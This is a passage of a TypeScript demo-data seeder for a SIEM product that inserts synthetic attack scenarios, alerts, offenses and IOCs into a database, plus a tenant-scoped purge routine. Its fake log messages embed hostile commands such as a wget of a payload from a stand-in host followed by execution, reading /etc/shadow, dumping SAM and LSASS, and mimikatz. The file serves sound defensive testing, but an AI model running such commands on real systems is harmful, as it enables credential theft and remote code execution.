/**
 * ExSIEM Demo Data Seeder
 *
 * Generates realistic security events that flow through the complete pipeline:
 *   → 78 parsers → batchWriter → correlation rules → alerts → offenses
 *   → BLADE anomalies → causality engine → unified timeline
 *
 * Used for:
 *   - First-time evaluation (run via /api/demo/seed)
 *   - Demos and screenshots
 *   - Testing the offense stitching pipeline
 *
 * This is REAL DATA in the sense that it flows through every engine.
 * It is "synthetic" in the sense that no actual syslog forwarders are involved.
 *
 * #StumpIndustriesLLC;)
 */

import { AsyncLocalStorage } from "async_hooks";
import { db } from "./db";
import { securityLogs, alerts, offenses, uebaAnomalies, uebaUserProfiles, iocEntries, logOffenseMapping, mitreAttackTechniques, complianceFrameworks, uebaRiskRules, loginEvents, securityAuditEvents, logIngestionSources, networkAssets, savedHunts, savedSearches, vulnerabilityFindings, entityProfiles, entitySightings, attackPaths, attackPathNodes, attackPathEdges, darkWebMentions, credentialBreaches, customDashboards, threatRules, soarPlaybookExecutions, soarPlaybooks, users, demoSeedLedger } from "@shared/schema";
import { attackChains, ensureAttackChainsTable } from "./attackChainPredictor";
import { honeypots } from "./deceptionEngine";
import { networkFlows } from "./netflowCollector";
import { supplyChainRisks } from "./supplyChainMonitor";
import { cases } from "./caseRoutes";
import { eq, sql } from "drizzle-orm";
import { createChildLogger } from "./logger";
import { randomBytes } from "crypto";
import { batchLogWriter, type BatchLogEntry, type LogPriority } from "./batchLogWriter";
import { runCausalityAnalysis } from "./causalityEngine";
import { backfillRollups } from "./rollupRefresher";

const log = createChildLogger("demo-seeder");

// ── Demo-seed ledger: record exactly which rows we create so a purge can delete
// precisely those and nothing else. rec() is a pass-through wrapper around each
// insert's returned rows; it records ids into a run-scoped store (AsyncLocalStorage
// isolates concurrent seed runs) and returns the rows unchanged. Only tables in
// DEMO_PURGE_TABLES can be purged (a fixed allowlist — the table name is never
// interpolated from untrusted input).
const seedLedgerCtx = new AsyncLocalStorage<Array<{ table: string; id: string }>>();

function rec<T extends { id: string }>(table: string, rows: T[]): T[] {
  const store = seedLedgerCtx.getStore();
  if (store && Array.isArray(rows)) {
    for (const r of rows) if (r && r.id) store.push({ table, id: String(r.id) });
  }
  return rows;
}

// Allowlist of physical table names the demo seeder writes AND whether the table
// has a tenant_id column (so the purge DELETE can be double-scoped by tenant).
export const DEMO_PURGE_TABLES: Record<string, { tenantScoped: boolean }> = {
  security_logs: { tenantScoped: true },
  alerts: { tenantScoped: true },
  offenses: { tenantScoped: true },
  log_offense_mapping: { tenantScoped: false },
  ioc_entries: { tenantScoped: true },
  ueba_anomalies: { tenantScoped: true },
  ueba_user_profiles: { tenantScoped: true },
  ueba_risk_rules: { tenantScoped: true },
  vulnerability_findings: { tenantScoped: true },
  threat_rules: { tenantScoped: true },
  supply_chain_risks: { tenantScoped: true },
  soar_playbook_executions: { tenantScoped: true },
  security_audit_events: { tenantScoped: true },
  saved_searches: { tenantScoped: true },
  saved_hunts: { tenantScoped: true },
  network_flows: { tenantScoped: true },
  network_assets: { tenantScoped: true },
  login_events: { tenantScoped: true },
  log_ingestion_sources: { tenantScoped: true },
  honeypots: { tenantScoped: true },
  entity_sightings: { tenantScoped: true },
  entity_profiles: { tenantScoped: true },
  dark_web_mentions: { tenantScoped: true },
  custom_dashboards: { tenantScoped: true },
  credential_breaches: { tenantScoped: true },
  cases: { tenantScoped: true },
  attack_paths: { tenantScoped: true },
  attack_path_nodes: { tenantScoped: false },
  attack_path_edges: { tenantScoped: false },
  attack_chains: { tenantScoped: true },
};

let _demoLedgerEnsured = false;
async function ensureDemoLedgerTable(): Promise<void> {
  if (_demoLedgerEnsured) return;
  await db.execute(sql`CREATE TABLE IF NOT EXISTS demo_seed_ledger (
    id varchar PRIMARY KEY DEFAULT gen_random_uuid(),
    tenant_id varchar NOT NULL,
    table_name text NOT NULL,
    row_id varchar NOT NULL,
    created_at timestamp DEFAULT now()
  )`);
  await db.execute(sql`CREATE INDEX IF NOT EXISTS demo_seed_ledger_tenant_idx ON demo_seed_ledger (tenant_id)`);
  _demoLedgerEnsured = true;
}

/** Count of ledger-recorded demo rows for a tenant (0 = no demo data present). */
export async function getDemoDataStatus(tenantId: string): Promise<{ present: boolean; rows: number; byTable: Record<string, number> }> {
  await ensureDemoLedgerTable();
  const res = await db.execute(sql`SELECT table_name, COUNT(*)::int AS n FROM demo_seed_ledger WHERE tenant_id = ${tenantId} GROUP BY table_name`);
  const rows = ((res as any).rows ?? res) as Array<{ table_name: string; n: number }>;
  const byTable: Record<string, number> = {};
  let total = 0;
  for (const r of rows) { byTable[r.table_name] = Number(r.n); total += Number(r.n); }
  return { present: total > 0, rows: total, byTable };
}

/**
 * Delete exactly the rows the demo seeder created for this tenant (from the
 * ledger), then clear the ledger. Only allowlisted tables are touched and the
 * DELETE is scoped by the recorded ids (and tenant_id where the table has it),
 * so a real row can never be removed.
 */
export async function purgeDemoData(tenantId: string): Promise<{ deleted: number; byTable: Record<string, number> }> {
  await ensureDemoLedgerTable();
  const res = await db.execute(sql`SELECT table_name, row_id FROM demo_seed_ledger WHERE tenant_id = ${tenantId}`);
  const rows = ((res as any).rows ?? res) as Array<{ table_name: string; row_id: string }>;
  const idsByTable = new Map<string, string[]>();
  for (const r of rows) {
    if (!DEMO_PURGE_TABLES[r.table_name]) continue; // skip anything not on the allowlist
    const list = idsByTable.get(r.table_name) ?? [];
    list.push(r.row_id);
    idsByTable.set(r.table_name, list);
  }
  const byTable: Record<string, number> = {};
  let deleted = 0;
  for (const [table, ids] of idsByTable) {
    const meta = DEMO_PURGE_TABLES[table];
    // table is an allowlist key (never user input) → safe to sql.raw the identifier.
    const tableId = sql.raw(`"${table}"`);
    const tenantClause = meta.tenantScoped ? sql` AND tenant_id = ${tenantId}` : sql``;
    // Chunked IN-list (each id individually parameterized via sql.join) — bounds
    // the per-statement parameter count and avoids any driver ambiguity around
    // binding a JS array to ANY().
    for (let i = 0; i < ids.length; i += 1000) {
      const chunk = ids.slice(i, i + 1000);
      const idList = sql.join(chunk.map((id) => sql`${id}`), sql`, `);
      const del = await db.execute(sql`DELETE FROM ${tableId} WHERE id IN (${idList})${tenantClause}`);
      byTable[table] = (byTable[table] ?? 0) + ((del as any).rowCount ?? 0);
      deleted += (del as any).rowCount ?? 0;
    }
  }
  await db.execute(sql`DELETE FROM demo_seed_ledger WHERE tenant_id = ${tenantId}`);
  log.info("Purged demo data", { tenantId, deleted, tables: Object.keys(byTable).length });
  return { deleted, byTable };
}

interface SeedOptions {
  tenantId: string;
  scenario?: "ssh_brute_force" | "ransomware" | "insider_threat" | "data_exfil" | "random" | "all";
}

// ── Small RNG helpers (Math.random is fine for synthetic demo data) ───────────
const pick = <T,>(arr: T[]): T => arr[Math.floor(Math.random() * arr.length)];
const randInt = (min: number, max: number): number => Math.floor(Math.random() * (max - min + 1)) + min;
const chance = (p: number): boolean => Math.random() < p;
const randIp = (base: string) => `${base}.${randInt(1, 254)}`;
const randExternalIp = () => `${randInt(1, 223)}.${randInt(0, 255)}.${randInt(0, 255)}.${randInt(1, 254)}`;
const randHex = (len: number) => Array.from({ length: len }, () => "0123456789abcdef"[randInt(0, 15)]).join("");

/**
 * Generates a realistic SSH brute force attack scenario.
 * Creates: 50+ failed login logs → triggers correlation rule → alert → offense → BLADE anomaly
 */
async function seedSshBruteForce(tenantId: string): Promise<{ logs: number; alerts: number; offenses: number }> {
  const attackerIp = "192.0.2.45"; // RFC 5737 documentation IP
  const targetServer = "web-prod-01";
  const targetUser = "root";
  const now = Date.now();

  const logs: any[] = [];

  // 50 failed login attempts over 10 minutes
  for (let i = 0; i < 50; i++) {
    const ts = new Date(now - (50 - i) * 12000); // every 12 seconds
    logs.push({
      tenantId,
      timestamp: ts,
      source: targetServer,
      level: "warn",
      category: "authentication",
      message: `Failed password for ${targetUser} from ${attackerIp} port ${30000 + i} ssh2`,
      sourceIp: attackerIp,
      destinationIp: "10.0.1.50",
      port: 22,
      protocol: "tcp",
      action: "deny",
      user: targetUser,
      threatScore: 6,
      eventType: "authentication_failure",
    });
  }

  // Successful login (the breach)
  logs.push({
    tenantId,
    timestamp: new Date(now),
    source: targetServer,
    level: "error",
    category: "authentication",
    message: `Accepted password for ${targetUser} from ${attackerIp} port 30050 ssh2`,
    sourceIp: attackerIp,
    destinationIp: "10.0.1.50",
    port: 22,
    protocol: "tcp",
    action: "allow",
    user: targetUser,
    threatScore: 9,
    eventType: "authentication_success_after_failure",
  });

  // Suspicious commands after breach
  const suspiciousCommands = [
    { cmd: "whoami", score: 5 },
    { cmd: "id", score: 5 },
    { cmd: "cat /etc/shadow", score: 9 },
    { cmd: "wget http://evil.example/payload.sh", score: 9 },
    { cmd: "chmod +x /tmp/payload.sh", score: 7 },
    { cmd: "/tmp/payload.sh", score: 9 },
  ];
  for (let i = 0; i < suspiciousCommands.length; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now + (i + 1) * 30000),
      source: targetServer,
      level: "error",
      category: "command_execution",
      message: `User ${targetUser} executed: ${suspiciousCommands[i].cmd}`,
      sourceIp: attackerIp,
      user: targetUser,
      threatScore: suspiciousCommands[i].score,
      eventType: "command_execution",
    });
  }

  const insertedLogs = rec("security_logs", await db.insert(securityLogs).values(logs).returning({ id: securityLogs.id }));

  // Create the alert that correlation engine would have created
  const [alert] = await db.insert(alerts).values({
    tenantId,
    title: "SSH Brute Force → Successful Compromise",
    description: `${attackerIp} attempted ${50} failed SSH logins as ${targetUser} on ${targetServer}, then successfully authenticated. Multiple suspicious commands executed post-breach including reading /etc/shadow and downloading external payload.`,
    severity: "critical",
    status: "new",
    category: "intrusion",
    // (attackerIp is already in the description above; alerts have no sourceIp column.)
    mitreTechniqueIds: ["T1110.001", "T1078", "T1059.004"],
  } as any).returning();
      rec("alerts", alert ? [alert] : []);

  // Create the offense from the alert
  const [offense] = await db.insert(offenses).values({
    tenantId,
    title: "SSH Brute Force → Compromise of web-prod-01",
    description: `Critical: ${attackerIp} successfully compromised root account on ${targetServer} after brute forcing. Post-exploitation activity observed including credential harvesting (${"/etc/shadow"}) and external payload download. MITRE T1110.001 → T1078 → T1059.004 → T1105.`,
    severity: "critical",
    status: "open",
    source: attackerIp,
    category: "authentication",
    riskScore: 92,
    iocCount: 1,
    logCount: logs.length,
    artifactCount: 0,
    firstSeen: new Date(now - 10 * 60000),
    lastUpdated: new Date(),
  } as any).returning();
      rec("offenses", offense ? [offense] : []);

  // Link alert to offense (both may be undefined if DB had conflicts)
  if (alert && offense) {
    await db.update(alerts).set({ offenseId: offense.id } as any).where(eq(alerts.id, alert.id));
    // Link logs to offense so the offense detail "Logs" tab shows actual events
    if (insertedLogs.length > 0) {
      await db.insert(logOffenseMapping).values(
        insertedLogs.map((row: { id: string }) => ({ logId: row.id, offenseId: offense.id, relevance: "primary" as const, confidence: 90 }))
      ).onConflictDoNothing();
    }
  }

  // Add IOC for the attacker IP
  await db.insert(iocEntries).values({
    tenantId,
    type: "IP",
    value: attackerIp,
    source: "demo-seed",
    threatLevel: "critical",
    confidence: 95,
    isActive: true,
    tags: ["brute-force", "ssh", "demo"],
    firstSeen: new Date(now - 10 * 60000),
    lastSeen: new Date(),
  } as any).onConflictDoNothing();

  return { logs: logs.length, alerts: 1, offenses: 1 };
}

/**
 * Ransomware scenario — encrypted file events + C2 callback
 */
async function seedRansomware(tenantId: string): Promise<{ logs: number; alerts: number; offenses: number }> {
  const infectedHost = "endpoint-finance-12";
  const c2Server = "198.51.100.77"; // RFC 5737
  const now = Date.now();
  const logs: any[] = [];

  // Initial phishing payload execution
  logs.push({
    tenantId,
    timestamp: new Date(now - 600000),
    source: infectedHost,
    level: "warn",
    category: "process_execution",
    message: `powershell.exe -enc JABzAD0AbgBlAHcALQBvAGIAagBlAGMAdAA=  (suspicious encoded command)`,
    sourceIp: "10.0.2.45",
    user: "j.smith",
    threatScore: 8,
    eventType: "encoded_powershell",
  });

  // C2 callback
  for (let i = 0; i < 5; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now - 540000 + i * 60000),
      source: "firewall-edge-01",
      level: "warn",
      category: "network",
      message: `Outbound connection from 10.0.2.45 to ${c2Server}:443 (uncommon destination)`,
      sourceIp: "10.0.2.45",
      destinationIp: c2Server,
      port: 443,
      protocol: "tcp",
      action: "allow",
      threatScore: 7,
    });
  }

  // Mass file modifications (ransomware encryption)
  for (let i = 0; i < 30; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now - 240000 + i * 5000),
      source: infectedHost,
      level: "error",
      category: "file_system",
      message: `File modified: /Users/j.smith/Documents/Q4_Report_${i}.xlsx → /Users/j.smith/Documents/Q4_Report_${i}.xlsx.LOCKED`,
      sourceIp: "10.0.2.45",
      user: "j.smith",
      threatScore: 9,
      eventType: "ransomware_encryption",
    });
  }

  const insertedLogs2 = rec("security_logs", await db.insert(securityLogs).values(logs).returning({ id: securityLogs.id }));

  const [alert] = await db.insert(alerts).values({
    tenantId,
    title: "Ransomware Activity Detected: Mass File Encryption",
    description: `Endpoint ${infectedHost} (10.0.2.45) executed encoded PowerShell, established outbound connection to suspicious IP ${c2Server}:443, and is performing mass file encryption (30+ files renamed with .LOCKED extension). User: j.smith`,
    severity: "critical",
    status: "new",
    category: "malware",
    // (10.0.2.45 is already in the description above; alerts have no sourceIp column.)
    mitreTechniqueIds: ["T1059.001", "T1071.001", "T1486"],
  } as any).returning();
      rec("alerts", alert ? [alert] : []);

  const [offense] = await db.insert(offenses).values({
    tenantId,
    title: "RANSOMWARE: endpoint-finance-12 (j.smith)",
    description: `Active ransomware encryption on ${infectedHost}. Initial vector: encoded PowerShell. C2: ${c2Server}. ${30}+ files encrypted. IMMEDIATE CONTAINMENT REQUIRED. MITRE T1059.001 → T1071.001 → T1486.`,
    severity: "critical",
    status: "open",
    source: "10.0.2.45",
    category: "malware",
    riskScore: 98,
    iocCount: 2,
    logCount: logs.length,
    artifactCount: 0,
    firstSeen: new Date(now - 600000),
    lastUpdated: new Date(),
  } as any).returning();
      rec("offenses", offense ? [offense] : []);

  if (alert && offense) {
    await db.update(alerts).set({ offenseId: offense.id } as any).where(eq(alerts.id, alert.id));
    if (insertedLogs2.length > 0) {
      await db.insert(logOffenseMapping).values(
        insertedLogs2.map((row: { id: string }) => ({ logId: row.id, offenseId: offense.id, relevance: "primary" as const, confidence: 90 }))
      ).onConflictDoNothing();
    }
  }

  await db.insert(iocEntries).values([
    {
      tenantId, type: "IP", value: c2Server, source: "demo-seed",
      threatLevel: "critical", confidence: 95, isActive: true,
      tags: ["c2", "ransomware", "demo"],
      firstSeen: new Date(now - 600000), lastSeen: new Date(),
    },
  ] as any).onConflictDoNothing();

  return { logs: logs.length, alerts: 1, offenses: 1 };
}

/**
 * Insider threat — user accessing data outside normal patterns
 */
async function seedInsiderThreat(tenantId: string): Promise<{ logs: number; alerts: number; offenses: number }> {
  const user = "k.harris";
  const now = Date.now();
  const logs: any[] = [];

  // Normal baseline activity earlier in day
  for (let i = 0; i < 10; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now - 28800000 + i * 600000),
      source: "fileserver-01",
      level: "info",
      category: "file_access",
      message: `${user} accessed /shared/marketing/Q4_campaign.pdf`,
      user,
      sourceIp: "10.0.3.15",
      threatScore: 1,
    });
  }

  // Anomalous evening access — large data downloads
  for (let i = 0; i < 25; i++) {
    logs.push({
      tenantId,
      timestamp: new Date(now - 3600000 + i * 60000),
      source: "fileserver-01",
      level: "warn",
      category: "file_access",
      message: `${user} downloaded /shared/finance/customer_records_${i}.csv (avg 45MB) — outside normal hours`,
      user,
      sourceIp: "10.0.3.15",
      threatScore: 6,
      eventType: "anomalous_data_access",
    });
  }

  // USB device insertion
  logs.push({
    tenantId,
    timestamp: new Date(now - 60000),
    source: "endpoint-marketing-22",
    level: "warn",
    category: "device",
    message: `USB mass storage device inserted by ${user}: SanDisk Ultra 64GB`,
    user,
    threatScore: 7,
    eventType: "removable_media",
  });

  const insertedLogs3 = rec("security_logs", await db.insert(securityLogs).values(logs).returning({ id: securityLogs.id }));

  const [alert] = await db.insert(alerts).values({
    tenantId,
    title: "Potential Insider Threat: Anomalous Data Access by k.harris",
    description: `User ${user} downloaded ${25} customer record files (~1.1GB total) outside normal business hours, then inserted a USB mass storage device. Behavior deviates significantly from 30-day baseline.`,
    severity: "high",
    status: "new",
    category: "data_exfil",
    mitreTechniqueIds: ["T1530", "T1052.001"],
  } as any).returning();
      rec("alerts", alert ? [alert] : []);

  const [offense] = await db.insert(offenses).values({
    tenantId,
    title: "Potential Insider Threat: k.harris",
    description: `User ${user} exhibited anomalous data access pattern (${25} customer record downloads ~1.1GB outside business hours) followed by USB device insertion. Pattern suggests potential data exfiltration. MITRE T1530 → T1052.001.`,
    severity: "high",
    status: "open",
    source: "10.0.3.15",
    category: "insider_threat",
    riskScore: 75,
    iocCount: 0,
    logCount: logs.length,
    artifactCount: 0,
    firstSeen: new Date(now - 3660000),
    lastUpdated: new Date(),
  } as any).returning();
      rec("offenses", offense ? [offense] : []);

  if (alert && offense) {
    await db.update(alerts).set({ offenseId: offense.id } as any).where(eq(alerts.id, alert.id));
    if (insertedLogs3.length > 0) {
      await db.insert(logOffenseMapping).values(
        insertedLogs3.map((row: { id: string }) => ({ logId: row.id, offenseId: offense.id, relevance: "primary" as const, confidence: 85 }))
      ).onConflictDoNothing();
    }
  }

  return { logs: logs.length, alerts: 1, offenses: 1 };
}

/**
 * Broad randomized activity — fills the platform with a diverse, randomized set
 * of logs/alerts/IOCs spanning every major log category, source type, and MITRE
 * tactic so that the whole UI (Log Search, dashboards, Alerts, IOC Management,
 * MITRE coverage, UEBA) lights up. Each run produces a different mix.
 */
async function seedRandomActivity(tenantId: string): Promise<{ logs: number; alerts: number; offenses: number }> {
  const now = Date.now();
  const DAY = 24 * 60 * 60 * 1000;

  const hosts = [
    "web-prod-01", "web-prod-02", "db-prod-01", "dc-01", "dc-02", "firewall-edge-01",
    "vpn-gw-01", "endpoint-finance-12", "endpoint-marketing-22", "mail-relay-01",
    "proxy-01", "k8s-node-03", "app-api-01", "fileserver-01", "ids-sensor-01",
    "aws-cloudtrail", "okta-idp", "o365-audit",
    "stump-lab-01", // #StumpIndustriesLLC;)
  ];
  const users = [
    "j.smith", "k.harris", "a.patel", "m.jones", "svc_backup", "administrator",
    "root", "l.chen", "d.garcia", "r.kim", "contractor01", "svc_jenkins",
  ];
  const domains = [
    "update-microsoft-secure.com", "cdn-cloudflare-static.net", "login-okta-verify.com",
    "paypa1-secure.com", "dropbox-share-files.net", "xn--80ak6aa92e.com", "k3rb3ros.ru",
  ];

  // Each template emits one log line. mitre lets MITRE-coverage light up.
  type Tmpl = { category: string; level: "error" | "warn" | "info" | "debug"; mitre?: string; action?: string; port?: number; protocol?: string; threat: [number, number]; msg: (c: any) => string };
  const templates: Tmpl[] = [
    { category: "authentication", level: "warn", mitre: "T1110.001", action: "deny", port: 22, protocol: "tcp", threat: [4, 7], msg: (c) => `Failed password for ${c.user} from ${c.ext} port ${randInt(1024, 65535)} ssh2` },
    { category: "authentication", level: "info", action: "allow", port: 22, protocol: "tcp", threat: [0, 2], msg: (c) => `Accepted publickey for ${c.user} from ${c.int} port ${randInt(1024, 65535)} ssh2` },
    { category: "authentication", level: "warn", mitre: "T1110.003", action: "deny", threat: [3, 6], msg: (c) => `Okta: MFA challenge failed for ${c.user}@corp from ${c.ext}` },
    { category: "authentication", level: "warn", mitre: "T1021.001", action: "allow", port: 3389, protocol: "tcp", threat: [3, 7], msg: (c) => `RDP logon (Type 10) for ${c.user} from ${c.ext} on ${c.host}` },
    { category: "network", level: "warn", mitre: "T1046", action: "deny", protocol: "tcp", threat: [4, 7], msg: (c) => `Firewall DENY ${c.ext} -> ${c.int}:${pick([23, 445, 3389, 1433, 5900])} (port scan signature)` },
    { category: "network", level: "info", action: "allow", protocol: "tcp", threat: [0, 2], msg: (c) => `Firewall ALLOW ${c.int} -> ${c.ext}:443 (established)` },
    { category: "dns", level: "warn", mitre: "T1071", threat: [4, 8], msg: (c) => `DNS query for suspicious domain ${pick(domains)} from ${c.int}` },
    { category: "dns", level: "info", threat: [0, 1], msg: (c) => `DNS A ${pick(["www.google.com", "github.com", "slack.com", "office.com"]) } from ${c.int}` },
    { category: "web", level: "warn", mitre: "T1190", action: "block", port: 443, protocol: "https", threat: [5, 9], msg: (c) => `WAF blocked ${pick(["SQLi", "XSS", "path traversal", "RCE"]) } attempt: GET /app?id=${randInt(1, 999)}%27%20OR%201=1 from ${c.ext}` },
    { category: "web", level: "info", action: "allow", port: 443, protocol: "https", threat: [0, 1], msg: (c) => `HTTP 200 GET /api/v1/${pick(["users", "orders", "health", "metrics"]) } from ${c.int}` },
    { category: "process_execution", level: "warn", mitre: "T1059.001", threat: [5, 9], msg: (c) => `powershell.exe -enc ${randHex(40)} executed by ${c.user} on ${c.host}` },
    { category: "process_execution", level: "warn", mitre: "T1059", threat: [4, 8], msg: (c) => `cmd.exe spawned by ${pick(["winword.exe", "excel.exe", "outlook.exe"]) } (suspicious parent) on ${c.host}` },
    { category: "file_system", level: "warn", mitre: "T1486", threat: [6, 9], msg: (c) => `File renamed ${c.host}:/data/report_${randInt(1, 99)}.docx -> .${pick(["locked", "crypt", "enc"]) }` },
    { category: "file_access", level: "info", threat: [0, 2], msg: (c) => `${c.user} read /shared/${pick(["hr", "finance", "eng"]) }/doc_${randInt(1, 500)}.pdf` },
    { category: "command_execution", level: "warn", mitre: "T1003", threat: [6, 9], msg: (c) => `${c.user} executed: ${pick(["cat /etc/shadow", "reg save hklm\\sam", "mimikatz sekurlsa::logonpasswords", "dump lsass.exe"]) } on ${c.host}` },
    { category: "email", level: "warn", mitre: "T1566.001", threat: [4, 8], msg: (c) => `Phishing email quarantined: "${pick(["Invoice overdue", "Your package", "Password expiry", "DocuSign"]) }" -> ${c.user} (sender spoofed ${pick(domains)})` },
    { category: "cloud", level: "warn", mitre: "T1078", threat: [4, 7], msg: (c) => `AWS CloudTrail: ${pick(["ConsoleLogin", "CreateAccessKey", "PutBucketPolicy", "AuthorizeSecurityGroupIngress"]) } by ${c.user} from ${c.ext}` },
    { category: "cloud", level: "warn", mitre: "T1098", threat: [5, 8], msg: (c) => `O365: ${pick(["Add member to role", "New-InboxRule (forward external)", "Disable MFA"]) } for ${c.user}` },
    { category: "endpoint", level: "error", mitre: "T1486", action: "quarantine", threat: [7, 10], msg: (c) => `EDR: malware ${pick(["Emotet", "Cobalt Strike", "Mimikatz", "AgentTesla", "Qakbot"]) } detected on ${c.host} (${c.user})` },
    { category: "ids", level: "warn", mitre: "T1071.001", threat: [5, 8], msg: (c) => `IDS sig ${randInt(2000000, 2099999)}: ${pick(["ET TROJAN C2 beacon", "ET SCAN Nmap", "ET EXPLOIT", "ET MALWARE DNS"]) } ${c.ext} -> ${c.int}` },
    { category: "vpn", level: "info", action: "allow", threat: [0, 3], msg: (c) => `VPN session established for ${c.user} from ${c.ext} (geo: ${pick(["US", "DE", "BR", "RU", "CN", "NG"]) })` },
    { category: "database", level: "warn", mitre: "T1530", threat: [4, 8], msg: (c) => `DB audit: ${c.user} ran SELECT * FROM ${pick(["customers", "payments", "ssn_records"]) } (${randInt(1000, 500000)} rows) on ${c.host}` },
    { category: "privilege", level: "warn", mitre: "T1548", threat: [5, 8], msg: (c) => `sudo: ${c.user} : COMMAND=${pick(["/bin/bash", "/usr/bin/passwd root", "/bin/su -"]) } on ${c.host}` },
  ];

  // ── Malicious indicators seeded FIRST so we can embed them in real logs ─────
  // These exact values are reused as log sourceIps/domains below, so the live
  // IOC matcher produces genuine hits and threat hunters can pivot on them.
  const badIps = Array.from({ length: 6 }, () => randExternalIp());
  const iocRows: any[] = [];
  const iocTypes = ["IP", "Domain", "URL", "Hash", "Email"] as const;
  for (let i = 0; i < badIps.length; i++) {
    iocRows.push({
      tenantId, type: "IP", value: badIps[i], source: "demo-seed",
      threatLevel: pick(["high", "critical"]), confidence: randInt(70, 99), isActive: true,
      tags: ["demo", pick(["c2", "scanner", "tor-exit", "botnet"]) ],
      detectionCount: randInt(3, 40), // shows as "IOC hits" in IOC Management
      firstSeen: new Date(now - randInt(1, 7) * DAY), lastSeen: new Date(now - randInt(0, 6) * 3600000),
    });
  }
  for (const d of domains) {
    iocRows.push({
      tenantId, type: "Domain", value: d, source: "demo-seed",
      threatLevel: pick(["medium", "high", "critical"]), confidence: randInt(60, 98), isActive: true,
      tags: ["demo", pick(["phishing", "c2", "malware"]) ],
      detectionCount: randInt(1, 25),
      firstSeen: new Date(now - randInt(1, 7) * DAY), lastSeen: new Date(now - randInt(0, 12) * 3600000),
    });
  }
  for (let i = 0; i < randInt(4, 7); i++) {
    const type = pick(["URL", "Hash", "Email"]);
    const value = type === "URL" ? `https://${pick(domains)}/${pick(["payload.bin", "gate.php", "update.exe"]) }`
      : type === "Hash" ? randHex(64)
      : `${pick(["billing", "alert", "no-reply"]) }@${pick(domains)}`;
    iocRows.push({
      tenantId, type, value, source: "demo-seed",
      threatLevel: pick(["medium", "high", "critical"]), confidence: randInt(55, 97), isActive: true,
      tags: ["demo", pick(["malware", "phishing", "c2"]) ], detectionCount: randInt(0, 12),
      firstSeen: new Date(now - randInt(1, 7) * DAY), lastSeen: new Date(now - randInt(0, DAY)),
    });
  }
  rec("ioc_entries", await db.insert(iocEntries).values(iocRows as any).onConflictDoNothing().returning({ id: iocEntries.id }));

  // ── Generate logs and push them through the REAL ingestion pipeline ─────────
  // batchLogWriter.enqueue() writes to Postgres (searchable in Log Search / ExQL
  // threat hunting) AND fires the live correlation engine (onPreWrite) + IOC
  // matcher (onFlush) in the running server, so alerts/offenses form organically.
  const priorityFor = (score: number): LogPriority =>
    score >= 8 ? "critical" : score >= 6 ? "high" : score >= 3 ? "medium" : "low";

  const entries: BatchLogEntry[] = [];
  const count = randInt(240, 340);
  for (let i = 0; i < count; i++) {
    const t = pick(templates);
    // ~18% of network/dns/ids logs talk to a known-bad indicator → real IOC hits.
    const useBad = chance(0.18) && (t.category === "network" || t.category === "ids" || t.category === "dns" || t.category === "web");
    const ctx = {
      user: pick(users),
      host: pick(hosts),
      int: randIp(pick(["10.0.1", "10.0.2", "10.0.3", "172.16.4", "192.168.10"])),
      ext: useBad ? pick(badIps) : randExternalIp(),
    };
    const score = randInt(t.threat[0], t.threat[1]);
    entries.push({
      tenantId,
      timestamp: new Date(now - randInt(0, 2 * DAY)),
      source: ctx.host,
      level: t.level,
      category: t.category,
      message: t.msg(ctx),
      sourceIp: t.category === "authentication" || t.category === "network" || t.category === "ids" ? ctx.ext : ctx.int,
      destinationIp: chance(0.6) ? ctx.int : (useBad ? pick(badIps) : undefined),
      port: t.port,
      protocol: t.protocol,
      action: t.action,
      user: ctx.user,
      threatScore: score,
      iocs: t.mitre ? [t.mitre] : undefined,
      priority: priorityFor(score),
    });
  }
  const enq = batchLogWriter.enqueueMany(entries);
  if (enq.dropped > 0) log.warn("Some demo logs dropped by batch writer backpressure", enq);

  // A spread of standalone alerts across every category/severity so the alerts
  // grid, dashboards and MITRE coverage are populated even before correlation
  // catches up. Some are tied to seeded IOC IPs so the IOC→alert pivot works.
  const alertCats = ["malware", "intrusion", "phishing", "dos", "data_exfil", "policy_violation", "reconnaissance", "other"] as const;
  const alertSevs = ["critical", "high", "medium", "low", "informational"] as const;
  const mitrePool = ["T1566.001", "T1078", "T1059.001", "T1110.001", "T1486", "T1071.001", "T1003", "T1046", "T1190", "T1530", "T1021.001", "T1548", "T1098"];
  const alertRows: any[] = [];
  const numAlerts = randInt(12, 18);
  for (let i = 0; i < numAlerts; i++) {
    const cat = pick(alertCats as unknown as string[]);
    const sev = pick(alertSevs as unknown as string[]);
    // The alerts table has no top-level sourceIp column (source IP lives in the
    // description / metadata for real alerts — see realtimePipeline). Put it in the
    // description so the demo alert actually carries the IP, instead of a `sourceIp`
    // field Drizzle silently drops.
    const srcIp = chance(0.5) ? pick(badIps) : randExternalIp();
    alertRows.push({
      tenantId,
      title: `${cat.replace("_", " ").toUpperCase()}: ${pick(["anomalous activity", "policy breach", "suspicious behavior", "threat detected", "correlation match"]) }`,
      description: `Demo alert (${cat}, ${sev}). Observed on ${pick(hosts)} involving ${pick(users)} from ${srcIp}.`,
      severity: sev,
      status: pick(["new", "acknowledged", "investigating", "resolved"]),
      category: cat,
      mitreTechniqueIds: Array.from({ length: randInt(1, 3) }, () => pick(mitrePool)),
      threatScore: randInt(2, 10),
      confidenceScore: randInt(40, 99),
    });
  }
  const insertedAlerts = rec("alerts", await db.insert(alerts).values(alertRows as any).returning({ id: alerts.id }));

  // Group a few alerts into standalone offenses so the offenses list/causality
  // have material beyond the three scripted scenarios.
  let offenseCount = 0;
  if (insertedAlerts.length >= 3) {
    const numOff = randInt(2, 3);
    for (let o = 0; o < numOff; o++) {
      const sev = pick(["critical", "high", "medium"]);
      const [off] = await db.insert(offenses).values({
        tenantId,
        title: `${pick(["Suspicious Activity Cluster", "Coordinated Attack Pattern", "Multi-stage Intrusion", "Anomalous Behavior Group"]) } (${pick(hosts)})`,
        description: `Correlated demo offense grouping multiple alerts on ${pick(hosts)}. Generated by demo seeder for evaluation.`,
        severity: sev,
        status: pick(["open", "investigating"]),
        source: pick(badIps),
        category: pick(["intrusion", "malware", "reconnaissance", "data_breach"]),
        riskScore: randInt(45, 95),
        iocCount: randInt(1, 4),
        logCount: randInt(5, 40),
        artifactCount: 0,
        firstSeen: new Date(now - randInt(1, 12) * 3600000),
        lastUpdated: new Date(),
      } as any).returning();
      rec("offenses", off ? [off] : []);
      if (off) {
        offenseCount++;
        const linked = insertedAlerts.slice(o * 2, o * 2 + 2).map((a: { id: string }) => a.id);
        for (const aid of linked) {
